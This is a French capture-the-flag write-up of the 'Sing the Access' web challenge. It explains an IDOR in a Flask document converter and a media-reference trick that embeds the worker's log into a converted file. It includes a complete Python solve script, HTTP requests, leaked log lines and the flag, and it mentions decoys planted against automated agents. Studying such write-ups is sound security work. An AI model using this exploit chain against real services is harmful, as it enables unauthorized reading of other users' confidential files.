# Sing the Access — web (id 68, docker)

Sing the Access est un challenge web signé bl0rph, de type docker : on lance une instance via `POST /api/v1/container` et on suit son statut avec `/api/v1/docker_status?challenge_id=68`. L'énoncé est court :

> whoever keeps uploading the company presentations to random online converters please stop

L'archive `dist.zip` fournit le code source de l'application Flask « Ghostwriter », un espace de travail documentaire où l'on uploade des présentations ODP/PPTX, où on les partage, et où un worker de conversion transforme les fichiers d'un format vers l'autre en produisant des artefacts téléchargeables. Un compte de démonstration est affiché sur la page `/session` : `yacine.b@shellmates.club` pour l'email et `ghostwriter` pour le mot de passe.

## Ghostwriter et le document verrouillé de Sarah

Dans `app/config.py`, le filigrane des copies est construit à partir du flag :

```python
COPY_WATERMARK = _watermark("GW_FLAG", "flag.txt", "GW-WATERMARK-UNSET-LOCAL-BUILD")
```

C'est donc le filigrane qui nous intéresse. Dans `app/seed.py`, le deck restreint `bureau-closed-session.odp`, propriété de Sarah Meziane, contient à la slide 6 :

```python
f"Copy watermark: {config.COPY_WATERMARK}"
```

Voilà la cible : lire ce document restreint, alors que notre utilisateur Yacine n'a aucun droit dessus (`visibility = "restricted"`, ce qui fait que `permissions_for()` renvoie un ensemble vide). Au démarrage, `seed.py` crée deux jobs de conversion en attente : un job de Yacine sur son deck public, et surtout un job de Sarah sur `bureau-closed-session.odp`. Le worker les exécute et enregistre un artefact `bureau-closed-session.pptx`.

Un autre chemin, plus discret, ouvre la porte. L'endpoint `GET /api/conversions/<job_id>/result` dans `app/api/conversions.py` est censé ne servir le résultat qu'au demandeur, mais il ne contrôle que le workspace :

```python
job = models.job(conn, job_id)
if job is None or job["workspace_id"] != user["workspace_id"]:
    return api_error("job_not_found", ...)
```

C'est un IDOR : n'importe quel membre du workspace peut télécharger le résultat d'un job d'un autre membre s'il connaît son `job_id`. Encore faut-il trouver celui de Sarah.

## Détourner le résolveur de médias du worker

Le worker de conversion écrit son journal dans `/srv/worker/var/log/conversion.log` (visible dans `app/worker/namespace.py`). Le résolveur de ressources (`app/worker/resolver.py`) résout les références média d'un deck **sous la racine du worker**, `/srv/worker`, y compris les chemins absolus. Une référence `/var/log/conversion.log` pointe donc vers `/srv/worker/var/log/conversion.log`, et le fichier se retrouve embarqué dans le PPTX converti, avec `resolution = worker-resource`.

Le log contient des lignes du type :

```text
... job=job_u94vv2fff8mm claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
```

On récupère ainsi le `job_id` de Sarah, puis l'IDOR permet de télécharger son PPTX converti et de lire la slide 6.

À noter au passage : l'application contient des leurres invisibles en caractères Unicode *Tags* dans certaines pages (`/overview`, `/settings`, annonces) ainsi qu'un faux endpoint `/internal/pipeline-selftest-c41d9a` qui affiche explicitement « Nothing here is part of the challenge ». Ce sont des pièges pour agents automatiques ; le vrai flag est dans le document restreint.

## Le script de résolution

Le script `challenges/web/sing-the-access/solve.py` fait toute la chaîne. Il se connecte avec le compte démo, fabrique un ODP minimal contenant un `<anim:audio xlink:href="/var/log/conversion.log"/>` (l'archive zip a un `mimetype` stocké sans compression et un `content.xml` qui déclare cette référence audio), l'uploade via `POST /api/documents`, demande une conversion ODP → PPTX via `POST /api/conversions` avec `{"document_id": ..., "target_format": "pptx"}`, attend la fin du job, télécharge l'artefact `/api/artifacts/<art_id>/content`, ouvre le ZIP PPTX et lit `ppt/media/conversion.log`. Il extrait ensuite le `job_id` de Sarah par expression régulière, appelle l'endpoint vulnérable `/api/conversions/<job_id>/result`, ouvre le PPTX récupéré et cherche le flag dans les XML des slides.

```python
#!/usr/bin/env python3
"""Sing the Access (id 68) — solveur.

1. Connexion avec le compte demo affiche sur /session.
2. Upload d'un ODP contenant une reference audio absolue /var/log/conversion.log.
   Le worker de conversion resout les references sous /srv/worker et embarque
   le fichier dans le PPTX de sortie (diagnostics/artefact).
3. On lit le log du worker pour recuperer le job de Sarah Meziane sur le deck
   restreint bureau-closed-session.odp.
4. GET /api/conversions/<job_id>/result ne verifie que workspace_id (pas le
   demandeur) : IDOR qui telecharge le PPTX converti du deck restreint, dont la
   slide 6 contient le flag (Copy watermark).
"""
import io, json, re, sys, time, zipfile
import requests, urllib3
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://id2a1si6sh37n8k4wvhlem-web-sing-the-access.instances.bsides.shellmates.club"
MIMETYPE = "application/vnd.oasis.opendocument.presentation"

def make_odp(refs, title="log probe"):
    ns = ('xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
          'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
          'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
          'xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" '
          'xmlns:smil="urn:oasis:names:tc:opendocument:xmlns:smil-compatible:1.0" '
          'xmlns:xlink="http://www.w3.org/1999/xlink" '
          'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"')
    refs_xml = "".join(
        f'<anim:par smil:begin="indefinite"><anim:audio xlink:href="{r}" xlink:type="simple" '
        f'xlink:show="embed" xlink:actuate="onLoad" anim:audio-level="1"/></anim:par>' for r in refs)
    content = f'''<?xml version="1.0" encoding="UTF-8"?>
<office:document-content {ns} office:version="1.3"><office:body><office:presentation>
<draw:page draw:name="page1"><draw:frame presentation:class="title"><draw:text-box><text:p>{title}</text:p></draw:text-box></draw:frame>
<anim:par presentation:node-type="timing-root"><anim:seq presentation:node-type="main-sequence">{refs_xml}</anim:seq></anim:par>
</draw:page></office:presentation></office:body></office:document-content>'''
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(zipfile.ZipInfo("mimetype"), MIMETYPE, compress_type=zipfile.ZIP_STORED)
        z.writestr("content.xml", content)
    return buf.getvalue()

def req(s, method, path, **kw):
    for i in range(15):
        try:
            return s.request(method, BASE + path, timeout=20, **kw)
        except Exception:
            time.sleep(0.3 * (i + 1))
    raise RuntimeError("network error")

s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
req(s, "GET", "/session")
r = req(s, "POST", "/session", data={"email": "yacine.b@shellmates.club", "password": "ghostwriter"}, allow_redirects=False)
print("[*] login:", r.status_code, r.headers.get("Location"))

r = req(s, "POST", "/api/documents", files={"file": ("log-probe.odp", make_odp(["/var/log/conversion.log"]), MIMETYPE)})
print("[*] upload:", r.status_code, r.text[:200])
doc_id = r.json()["id"]

r = req(s, "POST", "/api/conversions", json={"document_id": doc_id, "target_format": "pptx"})
print("[*] conversion:", r.status_code, r.text[:200])
job_id = r.json()["id"]
for _ in range(100):
    j = req(s, "GET", f"/api/conversions/{job_id}").json()
    if j["status"] in ("succeeded", "failed"):
        break
    time.sleep(0.2)
print("[*] job:", j["status"], j.get("error"))
assert j["status"] == "succeeded", j

art_id = j["artifacts"][-1]["id"]
data = req(s, "GET", f"/api/artifacts/{art_id}/content").content
z = zipfile.ZipFile(io.BytesIO(data))
log = z.read(next(n for n in z.namelist() if n.endswith("conversion.log"))).decode("utf-8", "replace")
print("---- worker log ----")
print(log)
m = re.findall(r"job=(job_[a-z0-9]+) claimed requester=s\.meziane@shellmates\.club source=bureau-closed-session\.odp", log)
assert m, "job de Sarah introuvable dans le log"
sarah_job = m[-1]
print("[*] IDOR sur le job de Sarah:", sarah_job)
rr = req(s, "GET", f"/api/conversions/{sarah_job}/result")
print("[*] result:", rr.status_code, len(rr.content))
z2 = zipfile.ZipFile(io.BytesIO(rr.content))
allxml = b"".join(z2.read(n) for n in z2.namelist() if n.endswith(".xml"))
flag = re.search(rb"shellmates\{[^}]+\}", allxml)
print("[+] FLAG:", flag.group(0).decode() if flag else "introuvable")
```

## Le journal du worker et le document restreint

Côté HTTP, l'upload ressemble à ceci :

```http
POST /api/documents
Content-Type: multipart/form-data

file=@log-probe.odp
```

Le log récupéré dans le PPTX de notre propre conversion contient notamment :

```text
2026-12-17T19:37:32+00:00 [info] job=job_zicjyr62c2ky claimed requester=yacine.b@shellmates.club source=media-showcase.odp odp->pptx
2026-12-17T19:37:32+00:00 [info] job=job_u94vv2fff8mm claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
2026-12-17T19:37:32+00:00 [info] job=job_u94vv2fff8mm succeeded embedded=0/0
```

On appelle alors l'IDOR :

```http
GET /api/conversions/job_u94vv2fff8mm/result
```

La réponse est un PPTX de 11 615 octets. Dans `ppt/slides/slide6.xml`, on lit :

```text
Document control
Classification: bureau only, sharing disabled in Ghostwriter
Copy watermark: shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
Delete your local copy after the meeting
```

Le flag obtenu est donc :

```text
shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
```
